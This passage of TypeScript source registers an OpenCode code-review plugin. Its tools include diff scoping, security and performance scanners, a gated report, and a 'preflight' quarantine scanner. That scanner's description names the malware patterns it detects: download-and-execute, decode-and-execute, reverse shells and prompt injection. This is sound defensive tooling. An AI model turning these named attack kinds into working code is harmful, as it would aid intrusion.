    // 8) Kesehatan bank memori sesi (proyek + global): duplikat persis,
    // key ganda kontradiktif, baris korup, handoff tanpa bagian wajib.
    try {
      const projectDir = path.join(root, ".agent-memory")
      const globalDir = path.join(process.env.XDG_CONFIG_HOME?.trim() || path.join(os.homedir(), ".config"), "opencode", "memory")
      const r = checkMemoryHealth([
        { label: "proyek", dir: projectDir },
        { label: "global", dir: globalDir },
      ])
      if (!r.banks.length) {
        checks.push({ name: "memory_health", status: "pass", message: "tidak ada bank memori sesi terdeteksi (proyek maupun global)" })
      } else if (!r.issues.length) {
        const total = r.banks.reduce((n, b) => n + b.entries, 0)
        checks.push({
          name: "memory_health",
          status: "pass",
          message: `${total} entri di ${r.banks.length} bank memori sesi sehat (tanpa duplikat/kontradiksi/baris korup; handoff lengkap bila ada)`,
        })
      } else {
        const first = r.issues[0]
        checks.push({
          name: "memory_health",
          status: "warn",
          message: `${r.issues.length} isu kesehatan memori; pertama ${first.message}`,
          fix: first.fix,
        })
      }
    } catch (err) {
      checks.push({ name: "memory_health", status: "warn", message: err instanceof Error ? err.message : String(err), fix: "periksa direktori bank memori (~/.config/opencode/memory dan <proyek>/.agent-memory)" })
    }
    // 9) Disiplin tool per sesi dari opencode.db (50 panggilan terakhir/sesi):
    // baca-file via shell, suite penuh lokal, rantai command dominan.
    try {
      const r = await auditSessions()
      if (!r.ok) {
        checks.push({ name: "session_discipline", status: "warn", message: `audit sesi tidak terbaca: ${r.error}`, fix: "periksa python3 di PATH dan keberadaan opencode.db (~/.local/share/opencode/opencode.db)" })
      } else {
        const issues = sessionDisciplineIssues(r.sessions)
        if (!issues.length) {
          checks.push({ name: "session_discipline", status: "pass", message: `${r.sessions.length} sesi terakhir patuh (jendela 50 tool call/sesi: tanpa baca-via-shell >=3x, suite penuh lokal, atau rantai dominan)` })
        } else {
          const first = issues[0]
          checks.push({ name: "session_discipline", status: "warn", message: `${issues.length} pola tidak tertib; pertama ${first.message}`, fix: first.fix })
        }
      }
    } catch (err) {
      checks.push({ name: "session_discipline", status: "warn", message: err instanceof Error ? err.message : String(err), fix: "periksa python3 di PATH dan keberadaan opencode.db" })
    }
    // 10) Coverage AGENTS.md proyek: root sesi + proyek saudara di induknya.
    try {
      const cov = checkAgentsCoverage(root)
      const issues = agentsCoverageIssues(cov)
      if (!issues.length) {
        checks.push({ name: "agents_coverage", status: "pass", message: `${cov.checked.length} proyek terperiksa, semua punya AGENTS.md lokal` })
      } else {
        checks.push({ name: "agents_coverage", status: "warn", message: issues[0].message, fix: issues[0].fix })
      }
    } catch (err) {
      checks.push({ name: "agents_coverage", status: "warn", message: err instanceof Error ? err.message : String(err), fix: "periksa direktori proyek induk dari root sesi" })
    }
    // Kode diagnostik stabil dipetakan sekali di jalur keluar (nama check =
    // kunci): kode tidak pernah berubah walau urutan/isi pemeriksaan bergeser.
    const DOCTOR_CODES: Record<string, string> = {
      schema_audit: "REV-DOC-001",
      schema_plugins: "REV-DOC-001",
      plugin_log: "REV-DOC-002",
      log_size: "REV-DOC-003",
      config_structure: "REV-DOC-004",
      context_budget: "REV-DOC-008",
      skills: "REV-DOC-005",
      scanner_selftest: "REV-DOC-006",
      version_consistency: "REV-DOC-007",
      memory_health: "REV-DOC-009",
      session_discipline: "REV-DOC-010",
      agents_coverage: "REV-DOC-011",
    }
    for (const c of checks) c.code = DOCTOR_CODES[c.name] ?? "REV-DOC-000"
    const ok = !checks.some((c) => c.status === "fail")
    void ctx
    return jsonResult({ ok, checks })
  }

  return { scope, code, security, performance, database, style, report, record, variants, outline, refs, schemaAudit, logSummary, preflight, loc, inventory, doctor }
}

export default Plugin.define({
  id: "reviewer",
  async setup(ctx) {
    const options = resolveOptions(ctx.options as Record<string, unknown> | undefined)
    const loc = ctx.location as any
    const root: string = loc?.project?.canonical ?? loc?.directory ?? process.cwd()
    const state: State = {
      root: String(root),
      options,
      activeSessions: new Map(),
      storage: (ctx as any).storage,
    }

    if (!options.enabled) {
      console.log("[reviewer] nonaktif")
      return
    }
    console.log(`[reviewer] aktif (root=${state.root}, forceOn=${options.forceOn}, tools tersembunyi sampai niat review terdeteksi)`)

    const tools = buildTools(state)

    const setActive = async (sessionID: string, value: boolean) => {
      state.activeSessions.set(sessionID, value)
      try {
        await state.storage?.set?.(`active:${sessionID}`, value)
      } catch {}
    }
    const isActive = async (sessionID: string): Promise<boolean> => {
      if (options.forceOn) return true
      const local = state.activeSessions.get(sessionID)
      if (local !== undefined) return local
      try {
        const stored = await state.storage?.get?.(`active:${sessionID}`)
        if (stored === true) {
          state.activeSessions.set(sessionID, true)
          return true
        }
      } catch {}
      return false
    }

    // Sembunyikan tool reviewer dari request model kecuali sesi ini
    // sedang dalam mode review (niat terdeteksi, /review-on, atau forceOn).
    try {
      if (typeof ctx.session?.hook === "function") {
        await ctx.session.hook("context", async (event: any) => {
          const sessionID = String(event.sessionID ?? "")
          let active = await isActive(sessionID)
          if (!active) {
            const text = extractLatestUserText(event.messages)
            if (text && detectReviewIntent(text)) {
              active = true
              await setActive(sessionID, true)
            }
          }
          if (!active && event.tools && typeof event.tools === "object") {
            for (const key of Object.keys(event.tools)) {
              if (key.startsWith("reviewer_")) delete event.tools[key]
            }
          }
        })
      }
    } catch (err) {
      console.error("[reviewer] pendaftaran hook context dilewati:", err)
    }

    // Override manual di dalam sesi: /review-on dan /review-off.
    try {
      if (typeof ctx.command?.transform === "function") {
        await ctx.command.transform((editor: any) => {
          editor.add({
            name: "review-on",
            description: "Aktifkan mode review untuk sesi ini (tool reviewer_* muncul pada request berikutnya)",
            execute: async ({ sessionID, prompt, delivery }: any) => {
              await setActive(String(sessionID), true)
              await ctx.session.prompt({
                ...prompt,
                sessionID,
                text: `Mode review aktif untuk sesi ini. Pakai tool reviewer_* (scope, code, security, performance, style, report) untuk meninjau perubahan sebelum rilis.\n${prompt?.text ?? ""}`,
                delivery,
              })
            },
          })
          editor.add({
            name: "review-off",
            description: "Nonaktifkan mode review untuk sesi ini (tool reviewer_* disembunyikan lagi)",
            execute: async ({ sessionID, prompt, delivery }: any) => {
              await setActive(String(sessionID), false)
              await ctx.session.prompt({
                ...prompt,
                sessionID,
                text: `Mode review nonaktif untuk sesi ini. Jangan pakai tool reviewer_*.\n${prompt?.text ?? ""}`,
                delivery,
              })
            },
          })
        })
      }
    } catch (err) {
      console.error("[reviewer] pendaftaran command dilewati:", err)
    }

    await ctx.tool.transform((editor) => {
      editor.namespace({
        name: "reviewer",
        description:
          "Reviewer tools for pre-release code review: diff scope with risk areas, code/security/performance/style scanners, and a gated report",
      })
      editor.add({
        name: "scope",
        description:
          "Determine the review scope: changed files (worktree/staged/base ref/a path), commits, diff stats, and risk areas (auth/payment/database/concurrency/network/ui/config). For a plain directory listing without review scope use builder_list_files.",
        input: {
          type: "object",
          properties: {
            base: { type: "string", description: "Base ref to diff against HEAD (e.g. main)" },
            staged: { type: "boolean", description: "Only staged changes" },
            path: { type: "string", description: "A specific file/directory to review instead of git scope" },
            repo: { type: "string", description: "Git repo subdir (auto-detected)" },
          },
          additionalProperties: false,
        },
        output: {
          type: "object",
          properties: {
            ok: { type: "boolean" },
            mode: { type: "string" },
            repo: { type: "string" },
            files: { type: "array", items: { type: "object", additionalProperties: true } },
            commits: { type: "array", items: { type: "string" } },
            areas: { type: "array", items: { type: "string" } },
            stats: { type: "object", additionalProperties: true },
            truncated: { type: "boolean" },
            error: { type: "string" },
          },
          required: ["ok"],
          additionalProperties: true,
        },
        options: { namespace: "reviewer", codemode: true },
        execute: tools.scope,
      })
      const scanInput = {
        type: "object",
        properties: {
          files: { type: "array", items: { type: "string" }, description: "Explicit files to scan (overrides scope)" },
          dir: { type: "string", description: "Directory to scan (default: files changed in the working tree)" },
          repo: { type: "string", description: "Git repo subdir for diff scope (auto-detected)" },
        },
        additionalProperties: false,
      }
      const scanOutput = {
        type: "object",
        properties: {
          ok: { type: "boolean" },
          findings: { type: "array", items: findingSchema },
          total: { type: "number" },
          files_scanned: { type: "number" },
          truncated: { type: "boolean" },
          error: { type: "string" },
        },
        required: ["ok"],
        additionalProperties: true,
      }
      editor.add({
        name: "code",
        description:
          "Scan code for review smells: empty catches, swallowed promises, debug leftovers, unsafe type casts, TODO markers, and lint suppressions. Static smells in changed code — for live build/runtime errors use builder_get_errors. Findings are saved for reviewer_report.",
        input: scanInput,
        output: scanOutput,
        options: { namespace: "reviewer", codemode: true },
        execute: tools.code,
      })
      editor.add({
        name: "security",
        description:
          "Deep code-security patterns beyond secrets: SQL/command injection shapes, weak crypto, disabled TLS verification, CORS wildcards, unsafe deserialization, SSRF/path-traversal shapes. (For hardcoded secrets use builder_audit_secrets.)",
        input: scanInput,
        output: scanOutput,
        options: { namespace: "reviewer", codemode: true },
        execute: tools.security,
      })
      editor.add({
        name: "performance",
        description:
          "Scan code hotspots: likely N+1 queries/fetches inside loops, SELECT *, queries without LIMIT, blocking sync calls, nested loops, and allocations inside loops. For bundle size/load time use builder_audit_performance.",
        input: scanInput,
        output: scanOutput,
        options: { namespace: "reviewer", codemode: true },
        execute: tools.performance,
      })
      editor.add({
        name: "database",
        description:
          "Scan database hazards in SQL/migrations/code: destructive DDL (DROP/TRUNCATE), DELETE/UPDATE without WHERE, ALTER DROP, foreign_keys=OFF, CREATE TABLE without PRIMARY KEY. Heuristic checklist, not a migration runner — pair with reviewer_security for injection patterns.",
        input: scanInput,
        output: scanOutput,
        options: { namespace: "reviewer", codemode: true },
        execute: tools.database,
      })
      editor.add({
        name: "style",
        description:
          "Check style consistency: run the project's own formatters/linters (gofmt/go vet/npm lint when configured), extract AGENTS.md conventions, and flag naming-style outliers.",
        input: scanInput,
        output: {
          type: "object",
          properties: {
            ok: { type: "boolean" },
            findings: { type: "array", items: findingSchema },
            total: { type: "number" },
            files_scanned: { type: "number" },
            truncated: { type: "boolean" },
            rules: { type: "array", items: { type: "string" } },
            formatters_run: { type: "array", items: { type: "string" } },
            error: { type: "string" },
          },
          required: ["ok"],
          additionalProperties: true,
        },
        options: { namespace: "reviewer", codemode: true },
        execute: tools.style,
      })
      editor.add({
        name: "report",
        description:
          "Aggregate all findings saved by the reviewer scanners in this project into a gated pre-release report (fail when any high-severity open finding exists). Manual findings closed via reviewer_record resolvedReason stay listed under resolvedFindings but leave the gate; verdict carries risk_level, merge_recommendation, and security_concerns derived from open findings. Release readiness (git/version/tag) is deployer_check_release.",
        input: {
          type: "object",
          properties: { repo: { type: "string", description: "Git repo subdir (auto-detected)" } },
          additionalProperties: false,
        },
        output: {
          type: "object",
          properties: {
            ok: { type: "boolean" },
            gate: { type: "string", enum: ["pass", "fail"] },
            counts: { type: "object", additionalProperties: true },
            verdict: { type: "object", additionalProperties: true },
            findings: { type: "array", items: findingSchema },
            resolvedFindings: { type: "array", items: { type: "object", additionalProperties: true } },
            truncated: { type: "boolean" },
            error: { type: "string" },
          },
          required: ["ok"],
          additionalProperties: true,
        },
        options: { namespace: "reviewer", codemode: true },
        execute: tools.report,
      })
      editor.add({
        name: "preflight",
        description:
          "Preflight-screen a repo before adopting it: fetch into a tmp quarantine without executing anything (git clone --no-checkout, or local dir/archive), then scan for planted-malware patterns (download-exec, decode+exec, reverse shells), prompt injection in docs, escaping symlinks, risky submodules, unsafe workflows, lifecycle install scripts, and manifest problems (invalid/missing name/version/license, declared paths that do not exist, stray .env files). Verdict blocked/warn/clean plus separate quality and trust scores; quarantine is deleted unless keepQuarantine. Submodule contents are cloned separately (depth 1, URL allowlist, path-validated) and scanned with path-prefixed findings unless scanSubmodules:false; obfuscated payloads (base64/escape/concat) are decoded and pattern-matched; anything not scanned is named in limitations.",
        input: {
          type: "object",
          properties: {
            url: { type: "string", description: "Git URL or local repo path to clone (exactly one of url/path)" },
            path: { type: "string", description: "Local directory or .zip/.tar/.tar.gz archive to scan in quarantine" },
            ref: { type: "string", description: "Git branch/tag to clone (url mode only)" },
            keepQuarantine: { type: "boolean", description: "Keep the quarantine dir for inspection (default false: deleted)" },
            scanSubmodules: { type: "boolean", description: "Clone (depth 1, allowlisted URLs) and scan submodule contents too (default true)" },
          },
          additionalProperties: false,
        },
        output: {
          type: "object",
          properties: { ok: { type: "boolean" } },
          required: ["ok"],
          additionalProperties: true,
        },
        options: { namespace: "reviewer", codemode: true },
        execute: tools.preflight,
      })
      editor.add({
        name: "loc",
        description:
          "Count lines by language (files/code/comments/blanks) for the project or a subdirectory, honoring .gitignore. Uses the tokei binary when available, otherwise a built-in approximate counter. If tokei exists but fails (spawn/timeout/unparsable or truncated output), the result says so in tokei_error while still falling back to native counts. Optionally list the largest files.",
        input: {
          type: "object",
          properties: {
            path: { type: "string", description: "Subdirectory to count (default: project root)" },
            files: { type: "boolean", description: "Also list largest files by lines (default false)" },
          },
          additionalProperties: false,
        },
        output: {
          type: "object",
          properties: { ok: { type: "boolean" } },
          required: ["ok"],
          additionalProperties: true,
        },
        options: { namespace: "reviewer", codemode: true },
        execute: tools.loc,
      })
      editor.add({
        name: "inventory",
        description:
          "Snapshot an installed plugin/package directory as an inventory (path, bytes, sha256 per source file; node_modules/.git/dist skipped) with an overall digest. With baselinePath (JSON {entries:[...]} inside the project) also reports drift: added/removed/changed files since the baseline was taken. Read-only.",
        input: {
          type: "object",
          properties: {
            dir: { type: "string", description: "Directory inside the project to inventory (default: project root)" },
            baselinePath: { type: "string", description: "Baseline inventory JSON inside the project to diff against (optional)" },
          },
          additionalProperties: false,
        },
        output: {
          type: "object",
          properties: { ok: { type: "boolean" } },
          required: ["ok"],
          additionalProperties: true,
        },
        options: { namespace: "reviewer", codemode: true },
        execute: tools.inventory,
      })
      editor.add({
        name: "doctor",
        description:
          "Health-check the local plugin ecosystem: schema burden of installed plugins (from schema audit), latest plugin load failures in the server log (latest run only, exact totals), log size, config structure, skill specs, a planted-fixture scanner selftest, package/tag version consistency, context-budget sanity (compaction/tool_output), session-memory bank health (exact duplicates, contradictory duplicate keys, corrupt lines, handoffs missing required parts), per-session tool discipline (shell file reads, full local suites, chained commands from opencode.db), and per-project AGENTS.md coverage. Each check reports a stable diagnostic code (REV-DOC-00x), PASS/WARN/FAIL status, and a concrete fix command where one applies. Read-only.",
        input: { type: "object", properties: {}, additionalProperties: false },
        output: {
          type: "object",
          properties: { ok: { type: "boolean" } },
          required: ["ok"],
          additionalProperties: true,
        },
        options: { namespace: "reviewer", codemode: true },
        execute: tools.doctor,
      })
      editor.add({
        name: "schema_audit",
        description:
          "Measure installed plugins' tool-schema burden: chars and approx tokens per tool (name+description+input), always-on vs gated split when a plugin exports a core set, heaviest tools first. Read-only; runs plugin setups against a stub context.",
        input: {
          type: "object",
          properties: {
            configPath: { type: "string", description: "opencode.json path (default: user config)" },
            pluginsDir: { type: "string", description: "Auto-discovered plugins dir (default: user config plugins/)" },
            top: { type: "integer", minimum: 1, maximum: 20, description: "Heaviest tools listed per plugin (default 8)" },
          },
          additionalProperties: false,
        },
        output: {
          type: "object",
          properties: { ok: { type: "boolean" } },
          required: ["ok"],
          additionalProperties: true,
        },
        options: { namespace: "reviewer", codemode: true },
        execute: tools.schemaAudit,
      })
      editor.add({
        name: "log_summary",
        description:
          "Summarize the OpenCode server log (~/.local/share/opencode/log/opencode.log by default): failed plugin loads, top HTTP error URLs, per-plugin load counts, and the latest run. Read-only.",
        input: {
          type: "object",
          properties: {
            path: { type: "string", description: "Log file path (default: user opencode.log)" },
            top: { type: "integer", minimum: 1, maximum: 50, description: "Rows per list (default 10)" },
          },
          additionalProperties: false,
        },
        output: {
          type: "object",
          properties: { ok: { type: "boolean" } },
          required: ["ok"],
          additionalProperties: true,
        },
        options: { namespace: "reviewer", codemode: true },
        execute: tools.logSummary,
      })
      editor.add({
        name: "record",
        description:
          "Record manual/semantic review findings (logic bugs, edge cases) into this project's findings store so reviewer_report's gate includes them. Duplicates are ignored; resubmitting an identical finding with resolvedReason closes it with that reason (counted in `resolved`), and resolved findings leave the gate but remain listed.",
        input: {
          type: "object",
          properties: {
            findings: {
              type: "array",
              items: {
                type: "object",
                properties: {
                  file: { type: "string", description: "Project-relative file path" },
                  line: { type: "integer", minimum: 1 },
                  severity: { type: "string", enum: ["high", "medium", "low"] },
                  type: { type: "string", description: "Slug like logic_bug, edge_case, race_risk" },
                  message: { type: "string" },
                  resolvedReason: { type: "string", description: "Optional one-sentence reason to close an existing identical finding (or record this one already resolved); 3-200 chars" },
                },
                required: ["file", "line", "severity", "type", "message"],
                additionalProperties: false,
              },
            },
            repo: { type: "string", description: "Git repo subdir (auto-detected)" },
          },
          required: ["findings"],
          additionalProperties: false,
        },
        output: {
          type: "object",
          properties: {
            ok: { type: "boolean" },
            added: { type: "number" },
            resolved: { type: "number" },
            total: { type: "number" },
            error: { type: "string" },
          },
          required: ["ok"],
          additionalProperties: true,
        },
        options: { namespace: "reviewer", codemode: true },
        execute: tools.record,
      })
      editor.add({
        name: "variants",
        description:
          "Compare two project directories (e.g. an OSS variant vs a premium variant): files, functions, and Go dependencies present on only one side, minus allowAOnly/allowBOnly prefixes.",
        input: {
          type: "object",
          properties: {
            a: { type: "string", description: "First project directory inside the session root" },
            b: { type: "string", description: "Second project directory inside the session root" },
            allowAOnly: { type: "array", items: { type: "string" }, description: "Path/function prefixes allowed to exist only in a (e.g. premium/*)" },
            allowBOnly: { type: "array", items: { type: "string" }, description: "Path/function prefixes allowed to exist only in b" },
          },
          required: ["a", "b"],
          additionalProperties: false,
        },
        output: {
          type: "object",
          properties: {
            ok: { type: "boolean" },
            a: { type: "object", additionalProperties: true },
            b: { type: "object", additionalProperties: true },
            only_in_a: { type: "object", additionalProperties: true },
            only_in_b: { type: "object", additionalProperties: true },
            shared_files: { type: "number" },
            shared_functions: { type: "number" },
            truncated: { type: "boolean" },
            error: { type: "string" },
          },
          required: ["ok"],
          additionalProperties: true,
        },
        options: { namespace: "reviewer", codemode: true },
        execute: tools.variants,
      })
      editor.add({
        name: "outline",
        description:
          "Compact outline of one source file: declarations with signatures and line ranges (Go funcs/methods/generics and types parsed properly; Python and mainstream JS/TS patterns). Read this instead of dumping hundreds of lines into context.",
        input: {
          type: "object",
          properties: { path: { type: "string", description: "File path inside the project" } },
          required: ["path"],
          additionalProperties: false,
        },
        output: {
          type: "object",
          properties: {
            ok: { type: "boolean" },
            path: { type: "string" },
            lines: { type: "number" },
            declarations: { type: "array", items: { type: "object", additionalProperties: true } },
            truncated: { type: "boolean" },
            error: { type: "string" },
          },
          required: ["ok"],
          additionalProperties: true,
        },
        options: { namespace: "reviewer", codemode: true },
        execute: tools.outline,
      })
      editor.add({
        name: "refs",
        description:
          "All definitions and usages of a symbol across a file or project (tests included by default), grouped as file:line occurrences classified definition/reference/test/import. Selector-aware for Go (pkg.Symbol and method calls count).",
        input: {
          type: "object",
          properties: {
            symbol: { type: "string", description: "Identifier or qualified name, e.g. HitungTotal or pkg.HitungTotal" },
            path: { type: "string", description: "File or directory scope inside the project (default: project root)" },
            includeTests: { type: "boolean", description: "Include test files (default true)" },
          },
          required: ["symbol"],
          additionalProperties: false,
        },
        output: {
          type: "object",
          properties: {
            ok: { type: "boolean" },
            symbol: { type: "string" },
            scope: { type: "string" },
            files_scanned: { type: "number" },
            occurrences: { type: "array", items: { type: "object", additionalProperties: true } },
            truncated: { type: "boolean" },
            error: { type: "string" },
          },
          required: ["ok"],
          additionalProperties: true,
        },
        options: { namespace: "reviewer", codemode: true },
        execute: tools.refs,
      })
    })
  },
})
